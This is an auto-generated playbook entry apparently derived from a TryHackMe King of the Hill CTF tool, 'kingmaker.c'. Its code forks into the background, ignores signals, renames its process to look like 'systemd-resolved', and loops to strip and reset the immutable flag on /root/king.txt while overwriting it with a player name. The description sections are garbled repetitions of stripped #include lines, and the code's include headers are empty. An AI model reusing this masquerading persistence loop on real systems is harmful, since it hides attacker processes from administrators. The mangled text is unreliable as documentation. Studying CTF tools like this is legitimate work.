# kingmaker

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1C086DCAA0307BE8`
> Repository: ChrisPritchard/ctf-writeups
> Original path: tryhackme-koth/tools/kingmaker.c
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-koth/tools/kingmaker.c
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** TryHackMe
**Difficulty:** 

## Description

include  include  include  include  include  include  include  include  define KING_PATH "/root/king.txt" define KING_USERNAME "Aquinas"

## Concept

include  include  include  include  include  include  include  include  define KING_PATH "/root/king.txt" define KING_USERNAME "Aquinas"

## Objective

Use the documented kingmaker script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- kingmaker
- miscellaneous

## Tools

file

## Phases

### analysis: Review the documented script

include  include  include  include  include  include  include  include  define KING_PATH "/root/king.txt" define KING_USERNAME "Aquinas"

**Expected:** The script's inputs and assumptions match the target.

### exploitation: kingmaker

Run the documented kingmaker script with challenge-specific values.

```c
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 

#define KING_PATH "/root/king.txt"
#define KING_USERNAME "Aquinas"

static inline void set_title(int argc, char **argv, const char *title) {
    int space = 0;

    for (int i = 0; i < argc; i++)
        space += strlen(argv[i]) + 1;

    memset(argv[0], '\0', space);
    strncpy(argv[0], title, space - 1);
}

static inline void write_file() {
    FILE *fp;

    fp = fopen(KING_PATH, "r");

    // unlock
    int flag = 0;
    ioctl(fileno(fp), FS_IOC_SETFLAGS, &flag);
    fclose(fp);

    chmod(KING_PATH, S_IWUSR | S_IRUSR);

    fp = fopen(KING_PATH, "w");
    fputs(KING_USERNAME, fp);
    fclose(fp);

    fp = fopen(KING_PATH, "r");

    chmod(KING_PATH, S_IRUSR | S_IRGRP | S_IROTH);

    // lock
    flag = 16;
    ioctl(fileno(fp), FS_IOC_SETFLAGS, &flag);

    fclose(fp);
}

int main(int argc, char *argv[]) {
    if (fork() != 0) exit(0);
    setsid();

    for (int i = 0; i < 10; i++)
      signal(i, SIG_IGN);

    set_title(argc, argv, "/lib/systemd/systemd-resolved");

    for (;;) {
        write_file();
        usleep(1000);
    }
}
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `tryhackme-koth/tools/kingmaker.c`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-koth/tools/kingmaker.c

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
